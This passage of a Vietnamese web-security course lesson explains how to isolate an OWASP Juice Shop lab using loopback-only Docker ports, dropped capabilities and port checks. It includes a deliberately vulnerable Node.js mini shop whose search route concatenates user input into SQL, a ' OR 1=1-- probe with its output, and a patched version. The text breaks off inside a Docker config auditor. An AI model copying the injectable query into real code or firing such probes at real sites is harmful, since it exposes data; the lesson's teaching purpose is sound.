<p>Nhìn sự tương phản trong hình trên: bên trái, lệnh <code>-p 3000:3000</code> phơi thẳng container cố ý có lỗ hổng ra mọi máy tính cùng mạng Wi-Fi (hoặc ra toàn Internet nếu chạy trên VPS). Bên phải, ghi rõ <code>-p 127.0.0.1:3000:3000</code> bọc container lại sao cho chỉ duy nhất trình duyệt và terminal trên chính máy bạn mới kết nối được vào cổng <code>3000</code>.</p>

<p>Khoá cổng về <code>127.0.0.1</code> mới là lớp bảo vệ thứ nhất. Ngay cả khi chạy trên laptop cá nhân, một ứng dụng cố ý có lỗ hổng nên nằm sau đủ <strong>4 lớp cách ly</strong>:</p>
<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Lớp 1 · Mạng</span><span class="lz-v">Luôn ánh xạ cổng rõ ràng là <code>127.0.0.1:3000:3000</code> để không thiết bị nào khác trong Wi-Fi, mạng trường hay Internet kết nối vào được.</span></div>
  <div class="lz-layer"><span class="lz-k">Lớp 2 · Hệ thống tệp</span><span class="lz-v"><strong>Không gắn (mount) bất kỳ thư mục nào của máy thật</strong> và tuyệt đối không gắn <code>/var/run/docker.sock</code>. Dù lỗ hổng trong app thử đọc được tệp bên trong container, mã nguồn, khoá SSH và tệp <code>.env</code> trên laptop của bạn vẫn hoàn toàn cách ly.</span></div>
  <div class="lz-layer"><span class="lz-k">Lớp 3 · Quyền tối thiểu</span><span class="lz-v">Tước toàn bộ đặc quyền hạt nhân Linux (<code>--cap-drop=ALL</code>), chặn leo thang đặc quyền (<code>--security-opt=no-new-privileges</code>), đồng thời giới hạn RAM (<code>--memory=512m</code>) và số tiến trình tối đa (<code>--pids-limit=256</code>).</span></div>
  <div class="lz-layer"><span class="lz-k">Lớp 4 · Trạng thái tạm</span><span class="lz-v">Dùng cờ <code>--rm</code> (hoặc <code>docker compose down -v</code>) để mỗi lần tắt là xoá sạch dữ liệu SQLite đã bị thử phá, buổi học sau bắt đầu lại từ trạng thái tinh tươm.</span></div>
</div>

<h4>Khởi chạy OWASP Juice Shop với lệnh Docker đã tăng cứng</h4>
<p>Nếu máy bạn đã cài Docker Desktop (macOS/Windows) hoặc Docker Engine (Linux), bạn gõ lệnh sau trên máy cá nhân. <em>(Đoạn lệnh này không chạy trong bộ demo Node ngoại tuyến của bài; bạn tự chạy trực tiếp trên terminal khi bật Docker. Nếu muốn ôn lại ảnh, container và ánh xạ cổng, xem thêm tuỳ chọn ở <a href="/courses/docker">khoá Docker</a>.)</em></p>
<pre><code class="language-bash"><span class="tok-comment"># Chạy trên máy cá nhân đã cài Docker (TUYỆT ĐỐI không chạy trên VPS công khai)</span>
docker run --rm &#92;
  --name juice-shop &#92;
  -p 127.0.0.1:3000:3000 &#92;
  --cap-drop=ALL &#92;
  --security-opt=no-new-privileges &#92;
  --memory=512m &#92;
  --pids-limit=256 &#92;
  bkimminich/juice-shop</code></pre>
<p>Hiểu rõ từng lá cờ để bạn không bao giờ sao chép lệnh một cách mù quáng:</p>
<ul>
  <li><code>--rm</code>: tự động xoá container ngay khi bạn dừng nó (<code>Ctrl+C</code> hoặc <code>docker stop juice-shop</code>), giúp dọn sạch phòng lab sau mỗi buổi học.</li>
  <li><code>--name juice-shop</code>: đặt tên dễ nhớ cho container để tiện kiểm tra hoặc tắt.</li>
  <li><code>-p 127.0.0.1:3000:3000</code>: nối cổng <code>3000</code> bên trong container vào <em>duy nhất</em> địa chỉ loopback <code>127.0.0.1</code> cổng <code>3000</code> trên máy thật.</li>
  <li><code>--cap-drop=ALL</code>: tước bỏ toàn bộ <strong>Linux capabilities (đặc quyền hạt nhân Linux chia nhỏ)</strong> mặc định như tạo gói tin mạng thô hay đổi chủ sở hữu tệp — những quyền một ứng dụng web Node.js không bao giờ cần.</li>
  <li><code>--security-opt=no-new-privileges</code>: chặn mọi tiến trình bên trong container tự nâng quyền thông qua các chương trình có cờ <code>setuid</code>/<code>setgid</code>.</li>
  <li><code>--memory=512m</code> và <code>--pids-limit=256</code>: khoá trần bộ nhớ RAM và số tiến trình tối đa, tránh tình huống thử nghiệm nhầm vòng lặp vô hạn hay fork bomb (bom nhân bản tiến trình) làm treo đơ cả laptop.</li>
  <li><em>Vì sao lệnh trên chưa gắn thẳng cờ <code>--read-only</code> (chỉ đọc toàn bộ hệ thống tệp)?</em> Vì lúc khởi động, OWASP Juice Shop cần tự tạo tệp cơ sở dữ liệu SQLite và tệp tạm bên trong container. Nếu bạn muốn bật thêm <code>--read-only</code>, cần ghép thêm vùng ghi tạm trong RAM bằng <code>--tmpfs</code> cho các thư mục dữ liệu/tạm mà ứng dụng cần ghi (có thể kiểm tra trước bằng lệnh <code>docker diff juice-shop</code>).</li>
</ul>

<h4>Tệp <code>docker-compose.yml</code> dùng lại mỗi buổi và cách kiểm chứng phòng lab đã thật sự kín</h4>
<p>Mỗi buổi học lại gõ tay đủ 7 lá cờ rất dễ quên mất <code>127.0.0.1:</code>. Hãy lưu sẵn cấu hình chuẩn vào một thư mục riêng (ví dụ <code>~/sec-lab/docker-compose.yml</code>) và luôn kiểm tra cổng trước khi mở trình duyệt <em>(minh hoạ chạy trên máy đã cài Docker; không chạy trong thư mục demo Node ngoại tuyến)</em>:</p>
<pre><code class="language-yaml"><span class="tok-comment"># ~/sec-lab/docker-compose.yml — khởi chạy bằng: docker compose up</span>
services:
  juice-shop:
    image: bkimminich/juice-shop:latest
    container_name: juice-shop-lab
    ports:
      - "127.0.0.1:3000:3000"
    cap_drop:
      - ALL
    security_opt:
      - no-new-privileges:true
    mem_limit: 512m
    pids_limit: 256
    restart: "no"</code></pre>
<p>Sau khi chạy <code>docker compose up</code>, mở thêm một cửa sổ terminal thứ hai và chạy nhanh 2 lệnh kiểm tra trước khi chạm vào trình duyệt:</p>
<pre><code class="language-bash"><span class="tok-comment"># 1. Xác nhận cột cổng bắt đầu bằng 127.0.0.1: (KHÔNG phải 0.0.0.0: hay :::)</span>
docker ps --format "table {{.Names}}&#92;t{{.Ports}}"
<span class="tok-comment"># Kỳ vọng thấy: 127.0.0.1:3000-&gt;3000/tcp</span>

<span class="tok-comment"># 2. Xác nhận ứng dụng phản hồi cục bộ và xem HTTP header</span>
curl -i http://127.0.0.1:3000/rest/admin/application-version

<span class="tok-comment"># 3. Học xong thì dọn sạch container và volume tạm</span>
docker compose down -v</code></pre>
<p>Giờ bạn mở <code>http://127.0.0.1:3000</code> trên trình duyệt. Thử thách nhập môn nổi tiếng của OWASP Juice Shop hoàn toàn vô hại nhưng dạy đúng kỹ năng trinh sát (reconnaissance — quan sát bề mặt ứng dụng): mở DevTools (<code>F12</code> → thẻ <strong>Sources</strong> / <strong>Network</strong>), đọc tệp JavaScript định tuyến ở frontend và tìm ra trang <strong>Score Board</strong> ẩn tại địa chỉ <code>http://127.0.0.1:3000/#/score-board</code>. Vừa mở được trang đó, Juice Shop sẽ báo bạn vượt qua thử thách đầu tiên và hiện danh sách toàn bộ thử thách chia theo độ khó (1 đến 6 sao) cùng nhóm lỗi OWASP, kèm gợi ý từng bước nếu bạn bị bí.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — "Mình chạy <code>docker run -p 3000:3000 bkimminich/juice-shop</code> trên VPS Linux, nhưng mình đã bật <code>ufw deny 3000</code> rồi nên bên ngoài không ai vào được đâu!"</strong> Sai hoàn toàn — và đây là cái bẫy khiến ngay cả người đã có kinh nghiệm cũng dính. Trên Linux, Docker Engine mặc định chèn thẳng luật chuyển tiếp gói tin vào chuỗi <code>DOCKER</code> của <code>iptables</code> / <code>nftables</code>, vốn được kiểm tra <em>TRƯỚC</em> các luật thông thường của tường lửa UFW. Kết quả là <code>-p 3000:3000</code> âm thầm đi xuyên qua UFW và phơi nguyên app cố ý có lỗ hổng ra cả Internet! Còn trên laptop macOS/Windows khi ngồi quán cà phê hay ký túc xá, <code>-p 3000:3000</code> mở <code>0.0.0.0</code>, cho phép bất kỳ ai cùng Wi-Fi truy cập <code>http://&lt;IP-LAN-của-bạn&gt;:3000</code>. Cách tránh: <strong>luôn viết <code>-p 127.0.0.1:3000:3000</code></strong>, không bao giờ dựng app cố ý có lỗ lên VPS công cộng, và luôn kiểm lại bằng <code>docker ps</code>.</p></div>

<h3>Luật chơi an toàn, đạo đức và góc kẻ xấu</h3>
<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-0-1-phong-thi-nghiem-a2.webp" alt="Minh hoạ ứng dụng thực hành cố ý có lỗ hổng được đặt gọn trong tủ hút kính phòng thí nghiệm, tách biệt bởi các lớp lá chắn khỏi ổ đĩa máy thật, khoá bí mật và mạng bên ngoài."></p>
<p>Tất cả các chương phía sau — từ SQL injection (<a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">1.1</a>), chèn lệnh hệ điều hành (<a href="/courses/web-security/learn?lessonSlug=sec-1-3-lenh">1.3</a>), SSRF (<a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">6.1</a>) cho tới công cụ quét tự động (<a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">10.2</a>) — đều nhắc lại <strong>6 Luật Chơi Không Thương Lượng</strong> dưới đây. Hãy thuộc lòng ngay từ hôm nay:</p>
<div class="callout warn"><strong>6 Luật Chơi An Toàn (Rules of Engagement) của cả khoá học:</strong>
<ol>
  <li><strong>Chỉ thử trên loopback hoặc nơi có uỷ quyền bằng văn bản:</strong> chỉ gửi payload vào phòng lab cục bộ của chính bạn ở <code>127.0.0.1</code> / <code>localhost</code>, nền tảng luyện tập chính thức (PortSwigger Web Security Academy, giải CTF — Capture The Flag — thi tìm cờ hợp pháp), hoặc mục tiêu có văn bản cho phép / chương trình Bug Bounty (thưởng tìm lỗi) trong đúng phạm vi công bố.</li>
  <li><strong>Tuyệt đối không dựng app cố ý có lỗ lên VPS công cộng:</strong> đặc biệt không bao giờ đặt chung trên máy chủ đang chạy website thật, PostgreSQL, Redis hay Nginx của bạn.</li>
  <li><strong>Không bao giờ gắn bí mật máy thật hay <code>docker.sock</code> vào container lab:</strong> giữ container tách hẳn khỏi <code>/</code>, <code>$HOME</code>, <code>/etc</code> và <code>/var/run/docker.sock</code>.</li>
  <li><strong>Chỉ dùng dữ liệu giả lập (synthetic data):</strong> không gõ mật khẩu thật, email cá nhân hay khoá API thật vào app thử, và không bao giờ chép bản sao dữ liệu khách hàng production về máy lab.</li>
  <li><strong>Kiểm cổng trước khi thử, tắt sạch khi học xong:</strong> luôn kiểm thấy <code>127.0.0.1:</code> trong <code>docker ps</code> trước khi bật công cụ, và dừng/xoá container ngay khi xong buổi học.</li>
  <li><strong>Gặp lỗi bất thường trên web thật thì DỪNG NGAY:</strong> nếu trong lúc lướt web bình thường bạn vô tình thấy lỗi phân quyền hoặc lộ thông tin trên một trang thật, <strong>ngừng thử thêm ngay lập tức</strong>. Không "gõ thử thêm một payload cho chắc" — nếu cần, hãy báo có trách nhiệm qua kênh liên hệ bảo mật chính thức của trang đó.</li>
</ol>
</div>

<h4>Tình huống giả định "nếu… thì sao" — 4 chuyện sinh viên rất dễ gặp</h4>
<ul>
  <li><strong>Nếu bạn chạy <code>-p 3000:3000</code> khi ngồi học ở quán cà phê hoặc Wi-Fi ký túc xá thì sao?</strong> Một người khác cùng mạng Wi-Fi có thể quét thấy cổng <code>3000</code> trên dải IP nội bộ, mở thẳng phiên bản Juice Shop trên máy bạn và dùng chính các lỗ hổng SSRF hay chạy mã sẵn có trong đó để dò dịch vụ đang chạy trên laptop hoặc mạng nội bộ.</li>
  <li><strong>Nếu bạn gắn <code>-v /var/run/docker.sock:/var/run/docker.sock</code> hoặc <code>-v $HOME:/work</code> vào một container cố ý có lỗ hổng thì sao?</strong> Tệp socket <code>docker.sock</code> tương đương quyền quản trị toàn bộ Docker daemon trên máy thật. Chỉ cần một lỗ hổng chèn lệnh hay đi ngược thư mục trong app thử là kẻ tấn công có thể đọc khoá SSH, bí mật cloud hoặc tự tạo một container đặc quyền mới gắn thẳng ổ đĩa gốc máy bạn (<strong>container escape — thoát khỏi container</strong>).</li>
  <li><strong>Nếu nhóm đồ án SWP391 chép bản sao cơ sở dữ liệu có dữ liệu thật vào môi trường dev/lab "để test cho giống thật" thì sao?</strong> Bất kỳ lỗ hổng thử nghiệm, dòng log in thừa hay chiếc laptop nào bị lộ sẽ lập tức biến thành sự cố rò rỉ dữ liệu cá nhân thật. Luôn sinh dữ liệu mồi hoàn toàn giả.</li>
  <li><strong>Nếu bạn thử gõ một dấu nháy đơn <code>'</code> hay <code>' OR 1=1--</code> lên cổng thông tin trường hoặc một shop nhỏ "chỉ xem chơi có lỗi không, chẳng lấy gì" thì sao?</strong> Hành vi dò quét không phép có thể kích hoạt cảnh báo tường lửa / IDS (Intrusion Detection System — hệ thống phát hiện xâm nhập), khiến IP hoặc tài khoản trường bị khoá, vô tình làm hỏng dữ liệu hoặc sập dịch vụ thật, và vi phạm pháp luật về an ninh mạng lẫn quy chế nhà trường.</li>
</ul>

<h4>Góc kẻ xấu: ngoài đời thật, kẻ tấn công làm gì với container và môi trường thử bị phơi ra mạng?</h4>
<p>Vì sao chúng ta kỹ tính tới từng chữ <code>127.0.0.1</code> và từng cờ Docker? Vì trên Internet, các hệ thống tự động của kẻ xấu rà quét liên tục để tìm đúng những cấu hình cẩu thả như vậy:</p>
<ul>
  <li><strong>Phơi cổng Docker API (<code>2375/tcp</code>) và container thừa đặc quyền (chiến dịch Kinsing và TeamTNT — nguồn: báo cáo Aqua Security Team Nautilus và Palo Alto Networks Unit 42, ghi nhận từ năm 2020 trở đi):</strong> Các chiến dịch tự động quét diện rộng tìm Docker API <code>2375</code> không xác thực (cũng như container web có lỗ hổng đặt công khai), rồi tạo container đào coin (cryptominer) và đánh cắp thông tin xác thực đám mây (hoặc lợi dụng container đặc quyền hay thư mục máy chủ gắn vào để thoát khỏi container). <em>Cách phòng:</em> không bao giờ mở cổng TCP của Docker daemon mà thiếu xác thực TLS hai chiều, luôn khoá cổng lab về <code>127.0.0.1</code>, tuyệt đối không gắn <code>docker.sock</code>, và bật <code>--cap-drop=ALL</code> cùng <code>--security-opt=no-new-privileges</code>.</li>
  <li><strong>Phơi môi trường staging, debug và app thử nghiệm ra Internet công cộng (nhóm OWASP A02:2025 Security Misconfiguration — Cấu hình bảo mật sai, trước là A05:2021; CWE-16 / CWE-215):</strong> Rất nhiều vụ xâm nhập thực tế không đi qua trang production đã phòng thủ kỹ, mà chui thẳng qua một máy chủ staging quên tắt, tuyến <code>/debug</code> bị bỏ quên hoặc bản sandbox dùng mật khẩu mặc định đặt công khai. <em>Cách phòng:</em> giữ môi trường thử nghiệm tránh xa Internet công cộng (chỉ chạy trên loopback hoặc sau VPN có xác thực), tắt toàn bộ tuyến debug trên production, và chỉ nạp dữ liệu giả lập.</li>
</ul>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — "Mình chỉ gõ thử <code>' OR 1=1--</code> vào ô tìm kiếm của một trang web thật xem nó có bị lỗi không thôi — có tải trộm dữ liệu nào đâu mà lo!"</strong> Về mặt pháp lý lẫn vận hành, <strong>kiểm thử không được phép vẫn là trái phép</strong>. Luật pháp tại nhiều quốc gia (bao gồm quy định về an ninh mạng và hành vi xâm nhập, can thiệp trái phép vào hệ thống mạng máy tính tại Việt Nam, cũng như đạo luật CFAA tại Hoa Kỳ và các luật tương tự) xét ở yếu tố <em>truy cập hoặc can thiệp không có thẩm quyền</em>, không cần chờ bạn trục lợi. Nguy hiểm hơn, một payload thử thiếu kiểm soát gửi vào cơ sở dữ liệu thật có thể vô tình sửa/xoá nhầm bản ghi, khoá tài khoản hàng loạt hoặc làm sập dịch vụ đang chạy. Hãy giữ 100% sự tò mò trong phòng lab <code>127.0.0.1</code> của chính bạn hoặc nền tảng luyện tập được cấp phép.</p></div>

<h4>Cách kiểm tra phát hiện phòng lab bị hở (và những cách làm tưởng đủ mà chưa đủ)</h4>
<p>Trước khi chạy bất kỳ công cụ kiểm thử nào hay để container chạy lâu, hãy tự kiểm tra cổng đang mở trực tiếp trên hệ điều hành của bạn:</p>
<ul>
  <li><strong>Bảng cổng Docker (mọi hệ điều hành):</strong> <code>docker ps --format "table {{.Names}}&#92;t{{.Ports}}"</code> — kiểm từng dòng phải ghi <code>127.0.0.1:...</code>.</li>
  <li><strong>macOS:</strong> <code>lsof -iTCP -sTCP:LISTEN -nP | grep 3000</code> — phải hiện <code>127.0.0.1:3000</code>, không được là <code>*:3000</code>.</li>
  <li><strong>Linux:</strong> <code>ss -tulpn | grep 3000</code> — phải hiện <code>127.0.0.1:3000</code>, không được là <code>0.0.0.0:3000</code> hay <code>[::]:3000</code>.</li>
  <li><strong>Windows (PowerShell/CMD):</strong> <code>netstat -ano | findstr :3000</code> — kiểm cột địa chỉ cục bộ phải là <code>127.0.0.1:3000</code>.</li>
  <li><strong>Soi chi tiết container &amp; công cụ ở công ty:</strong> chạy <code>docker inspect juice-shop-lab</code> để đọc đúng các mục <code>HostConfig.PortBindings</code>, <code>Binds</code>, <code>CapDrop</code>, <code>Privileged</code>; trong quy trình CI, các đội ngũ tự động quét cấu hình Docker bằng <strong>Trivy</strong>, <strong>Docker Scout</strong> và <strong>Hadolint</strong> (học tiếp ở <a href="/courses/web-security/learn?lessonSlug=sec-7-3-docker-ci">Bài 7.3</a> và <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a>).</li>
</ul>

<table>
  <thead>
    <tr><th>Tình huống dựng lab / Docker</th><th>Cách làm TƯỞNG ĐỦ nhưng CHƯA ĐỦ</th><th>Cách làm ĐÚNG chuẩn kỹ sư</th></tr>
  </thead>
  <tbody>
    <tr><td>Chạy Juice Shop với <code>-p 3000:3000</code></td><td>"VPS của mình đã bật <code>ufw deny 3000</code> rồi"</td><td>Luôn ghi rõ <code>-p 127.0.0.1:3000:3000</code> (Docker vượt qua UFW trên Linux) và chạy lab trên máy cá nhân, không chạy trên VPS thật</td></tr>
    <tr><td>Giấu app thử trên máy chủ công cộng</td><td>"Đổi sang cổng lạ <code>48921</code> cho không ai đoán ra" (<em>security by obscurity — bảo mật bằng cách giấu</em>)</td><td>Bot quét cổng tự động tìm ra cả cổng cao; giữ app cố ý có lỗ ở <code>127.0.0.1</code> (hoặc đi qua SSH tunnel có xác thực trên máy thử tách biệt hoàn toàn)</td></tr>
    <tr><td>Chạy container cố ý có lỗ bằng quyền mặc định</td><td>"Docker vốn đã cách ly rồi, cần gì thêm cờ"</td><td>Thêm <code>--cap-drop=ALL</code>, <code>--security-opt=no-new-privileges</code>, <code>--memory</code>, <code>--pids-limit</code> và không gắn thư mục máy thật (không <code>docker.sock</code>, không <code>$HOME</code>)</td></tr>
    <tr><td>Dùng lại phòng lab qua nhiều buổi</td><td>Bấm <code>Ctrl+C</code> rồi bỏ mặc container cũ và dữ liệu thử lộn xộn</td><td>Chạy kèm <code>--rm</code> hoặc dọn bằng <code>docker compose down -v</code> để mỗi buổi bắt đầu sạch sẽ</td></tr>
    <tr><td>Nạp dữ liệu vào phòng lab</td><td>Chép bản sao CSDL thật từ production hoặc nhập mật khẩu Gmail thật của mình</td><td>Dùng hoàn toàn dữ liệu giả lập (synthetic seed) và token giả</td></tr>
  </tbody>
</table>

<h3>Chạy thử từng bước: tự dựng Mini Lab, viết bộ kiểm cấu hình Docker và bộ gác cổng phạm vi</h3>
<p>Ngay cả khi bạn chưa kịp tải ảnh Docker, bạn vẫn thực hành trọn vẹn vòng lặp <strong>phá → quan sát → vá → viết test</strong> ngay bây giờ bằng thuần Node.js. Nhắc lại <strong>Luật 1</strong>: toàn bộ 4 kịch bản dưới đây chạy <strong>100% cục bộ trên chính máy của bạn</strong> với cơ sở dữ liệu SQLite trong RAM và các đối tượng yêu cầu hướng về <code>127.0.0.1</code> — không gọi mạng ngoài và không cài thêm bất kỳ gói nào.</p>
<p><strong>Yêu cầu phiên bản Node.js:</strong> dùng <strong>Node.js 22.13 trở lên</strong> (hoặc 23.4+, gồm cả bản 26) để chạy <code>node:sqlite</code> không cần cờ (nếu Node 22.x/23.x in dòng cảnh báo <code>ExperimentalWarning</code> thì hoàn toàn bình thường; bản 22.5–22.12 cần thêm cờ <code>--experimental-sqlite</code>). Giống Bài 0.8 và 0.9, Demo 1 dùng chuẩn <code>Request</code>/<code>Response</code> tích hợp sẵn trong tiến trình để chạy mượt trên cả macOS, Windows và Linux mà không bao giờ vướng lỗi trùng cổng hay tường lửa.</p>
<p><em>Giải thích nhanh cú pháp JavaScript trước khi đọc Demo 1:</em> dòng <code>export function createMiniLab({ hardened = false } = {})</code> là <strong>bóc tách tham số đối tượng kèm giá trị mặc định (destructuring default)</strong> — gọi <code>createMiniLab()</code> không truyền gì thì <code>hardened</code> tự lấy <code>false</code>, còn gọi <code>createMiniLab({ hardened: true })</code> thì bật chế độ đã vá. Hàm <code>encodeURIComponent("' OR 1=1--")</code> mã hoá khoảng trắng và dấu nháy thành chuỗi truy vấn URL hợp lệ (<code>%27%20OR%201%3D1--</code>) giống hệt trình duyệt.</p>

<h4>Bước 1 — Tự dựng và chạy Mini Shop cố ý có lỗ hổng (rồi tự tay vá)</h4>
<p>Lưu tệp sau thành <code>chay/sec-0-1-phong-thi-nghiem/01-mini-lab-co-lo.mjs</code> rồi chạy <code>node chay/sec-0-1-phong-thi-nghiem/01-mini-lab-co-lo.mjs</code>. Hãy nhìn cách Chế độ 1 tái hiện hai kiểu lỗi kinh điển của OWASP Juice Shop — tuyến <code>/api/search</code> nối chuỗi SQL làm lộ sản phẩm ẩn chứa cờ (flag), cộng với tuyến <code>/api/debug/config</code> bỏ quên — còn Chế độ 2 vá gọn cả hai:</p>
<pre><code class="language-javascript"><span class="tok-comment">// 01-mini-lab-co-lo.mjs — Mini shop cố ý có lỗ chạy 100% cục bộ bằng Node.js (không cần Docker/npm).</span>
<span class="tok-comment">// Dùng node:sqlite có sẵn (Node 22.13+ không cần cờ) và Web Standard Request/Response.</span>
import { DatabaseSync } from 'node:sqlite';
import { pathToFileURL } from 'node:url';

export function createMiniLab({ hardened = false } = {}) {
  const db = new DatabaseSync(':memory:');
  db.exec(&#96;
    CREATE TABLE products (
      id INTEGER PRIMARY KEY,
      name TEXT NOT NULL,
      price INTEGER NOT NULL,
      is_hidden INTEGER NOT NULL DEFAULT 0
    );
    INSERT INTO products (name, price, is_hidden) VALUES
      ('Apple Juice', 25000, 0),
      ('Orange Juice', 28000, 0),
      ('LAB_FLAG{hidden_item_exposed}', 0, 1);
  &#96;);

  async function handle(request) {
    const url = new URL(request.url);

    <span class="tok-comment">// Tuyến 1: tìm kiếm sản phẩm (nối chuỗi SQL lỗi vs. truy vấn tham số hoá an toàn)</span>
    if (request.method === 'GET' &amp;&amp; url.pathname === '/api/search') {
      const q = url.searchParams.get('q') ?? '';
      let rows;
      if (!hardened) {
        <span class="tok-comment">// CÓ LỖ HỔNG: nối thẳng chuỗi người dùng nhập vào câu lệnh SQL</span>
        const sql =
          "SELECT id, name, price FROM products WHERE is_hidden = 0 AND name LIKE '%" +
          q +
          "%'";
        rows = db.prepare(sql).all();
      } else {
        <span class="tok-comment">// ĐÃ VÁ: truy vấn tham số hoá tách riêng cấu trúc SQL khỏi dữ liệu người dùng</span>
        const stmt = db.prepare(
          'SELECT id, name, price FROM products WHERE is_hidden = 0 AND name LIKE ?'
        );
        rows = stmt.all('%' + q + '%');
      }
      return Response.json({ count: rows.length, items: rows }, { status: 200 });
    }

    <span class="tok-comment">// Tuyến 2: tuyến debug bỏ quên (Security Misconfiguration — OWASP A02:2025)</span>
    if (request.method === 'GET' &amp;&amp; url.pathname === '/api/debug/config') {
      if (hardened) {
        return Response.json({ error: 'Not Found' }, { status: 404 });
      }
      return Response.json(
        {
          appEnv: 'lab-vulnerable',
          dbEngine: 'sqlite-in-memory',
          scoreBoardHint: '/#/score-board',
          fakeAdminEmail: 'admin@mini-juice.local',
        },
        { status: 200 }
      );
    }

    return Response.json({ error: 'Not Found' }, { status: 404 });
  }

  return { handle, close: () =&gt; db.close() };
}

async function runScenario(label, hardened) {
  console.log('=== ' + label + ' ===');
  const lab = createMiniLab({ hardened });

  const calls = [
    ['Normal search (Apple)', 'http://127.0.0.1:18510/api/search?q=Apple'],
    [
      'SQLi probe on lab',
      'http://127.0.0.1:18510/api/search?q=' + encodeURIComponent("' OR 1=1--"),
    ],
    ['Debug config probe', 'http://127.0.0.1:18510/api/debug/config'],
  ];

  for (const [title, targetUrl] of calls) {
    const res = await lab.handle(new Request(targetUrl, { method: 'GET' }));
    const data = await res.json();
    console.log('[' + title + '] HTTP ' + res.status + ' -&gt; ' + JSON.stringify(data));
  }

  lab.close();
}

if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href) {
  await runScenario('MODE 1: DELIBERATELY VULNERABLE LAB (hardened = false)', false);
  console.log('');
  await runScenario('MODE 2: PATCHED APP (hardened = true)', true);
}</code></pre>
<div class="out">=== MODE 1: DELIBERATELY VULNERABLE LAB (hardened = false) ===
[Normal search (Apple)] HTTP 200 -&gt; {"count":1,"items":[{"id":1,"name":"Apple Juice","price":25000}]}
[SQLi probe on lab] HTTP 200 -&gt; {"count":3,"items":[{"id":1,"name":"Apple Juice","price":25000},{"id":2,"name":"Orange Juice","price":28000},{"id":3,"name":"LAB_FLAG{hidden_item_exposed}","price":0}]}
[Debug config probe] HTTP 200 -&gt; {"appEnv":"lab-vulnerable","dbEngine":"sqlite-in-memory","scoreBoardHint":"/#/score-board","fakeAdminEmail":"admin@mini-juice.local"}

=== MODE 2: PATCHED APP (hardened = true) ===
[Normal search (Apple)] HTTP 200 -&gt; {"count":1,"items":[{"id":1,"name":"Apple Juice","price":25000}]}
[SQLi probe on lab] HTTP 200 -&gt; {"count":0,"items":[]}
[Debug config probe] HTTP 404 -&gt; {"error":"Not Found"}</div>
<p>Đặt hai nửa kết quả cạnh nhau. Ở Chế độ 1, chuỗi tìm kiếm <code>' OR 1=1--</code> phá khỏi dấu nháy của <code>LIKE '%...%'</code>, vượt qua điều kiện <code>is_hidden = 0</code> và lôi thẳng dòng bí mật <code>LAB_FLAG{hidden_item_exposed}</code> ra ngoài (chúng ta sẽ mổ xẻ sâu SQL injection ở <a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">Bài 1.1</a>), đồng thời <code>/api/debug/config</code> để lộ cấu hình nội bộ. Sang Chế độ 2, đúng hai phép thử đó trả về 0 dòng và <code>HTTP 404</code>, trong khi tìm kiếm bình thường chữ <code>Apple</code> vẫn hoạt động nguyên vẹn. <em>(Lưu ý: biến <code>hardened</code> chỉ là công tắc minh hoạ để một tệp trình diễn được cả trước và sau khi vá; trong mã thật tuyệt đối không để công tắc lỗi — luôn dùng truy vấn tham số hoá và bỏ hẳn tuyến debug.)</em></p>

<h4>Bước 2 — Viết bộ kiểm tra tự động an toàn cấu hình Docker Lab</h4>
<p>Thay vì trông chờ trí nhớ xem đã đủ 6 quy tắc cách ly Docker hay chưa, hãy biến 6 luật đó thành mã kiểm tra tự động chạy trước khi khởi động container. Lưu <code>chay/sec-0-1-phong-thi-nghiem/02-kiem-cau-hinh-lab.mjs</code> và chạy:</p>
<pre><code class="language-javascript"><span class="tok-comment">// 02-kiem-cau-hinh-lab.mjs — Kiểm tra độ an toàn của cấu hình Docker lab trước khi chạy app có lỗ.</span>
import { pathToFileURL } from 'node:url';

const DANGEROUS_HOST_PATHS = ['/var/run/docker.sock', '/etc', '/root', '/home', '/Users'];

export function auditLabContainer(config) {
  const findings = [];

  <span class="tok-comment">// Luật 1: mọi cổng mở ra ngoài phải gắn rõ vào 127.0.0.1 (hostIP:hostPort:containerPort)</span>
  for (const portSpec of config.ports ?? []) {
    const parts = portSpec.split(':');
    const isLoopback = parts.length === 3 &amp;&amp; parts[0] === '127.0.0.1';
    if (!isLoopback) {
      findings.push({
        level: 'CRITICAL',
        rule: 'LOOPBACK_ONLY',
        detail:
          'Port "' +
          portSpec +
          '" exposes the vulnerable app to LAN/Internet (use "127.0.0.1:' +
          portSpec +
          '").',
      });
    }
  }

  <span class="tok-comment">// Luật 2: cấm gắn thư mục gốc máy thật, thư mục cá nhân hoặc docker.sock</span>
  for (const vol of config.volumes ?? []) {
    const hostPath = vol.split(':')[0];
    const isDangerous =
      hostPath === '/' ||
      DANGEROUS_HOST_PATHS.some((p) =&gt; hostPath === p || hostPath.startsWith(p + '/'));
    if (isDangerous) {
      findings.push({
        level: 'CRITICAL',
        rule: 'NO_DANGEROUS_MOUNTS',
        detail: 'Mount "' + vol + '" lets a compromised lab touch the host OS or Docker daemon.',
      });
    }
  }

  <span class="tok-comment">// Luật 3: không bao giờ chạy container lab ở chế độ đặc quyền (privileged)</span>
  if (config.privileged) {
    findings.push({
      level: 'CRITICAL',
      rule: 'NO_PRIVILEGED',
      detail: 'privileged=true disables core Linux container isolation.',
    });
  }

  <span class="tok-comment">// Luật 4: tước toàn bộ đặc quyền hạt nhân Linux mặc định</span>
  if (!Array.isArray(config.capDrop) || !config.capDrop.includes('ALL')) {
    findings.push({
      level: 'HIGH',
      rule: 'DROP_CAPABILITIES',
      detail: 'Add --cap-drop=ALL so the app cannot abuse extra Linux kernel capabilities.',
    });
  }

  <span class="tok-comment">// Luật 5: chặn leo thang đặc quyền qua setuid bên trong container</span>
  if (!config.noNewPrivileges) {
    findings.push({
      level: 'HIGH',
      rule: 'NO_NEW_PRIVILEGES',
      detail: 'Add --security-opt=no-new-privileges to prevent privilege escalation.',
    });
  }

  <span class="tok-comment">// Luật 6: giới hạn RAM và số tiến trình tối đa để tránh treo máy</span>
  if (!config.memoryLimit || !config.pidsLimit) {
    findings.push({
      level: 'MEDIUM',
      rule: 'RESOURCE_LIMITS',
      detail: 'Set both memoryLimit (e.g. "512m") and pidsLimit (e.g. 256).',
    });
  }

  return {
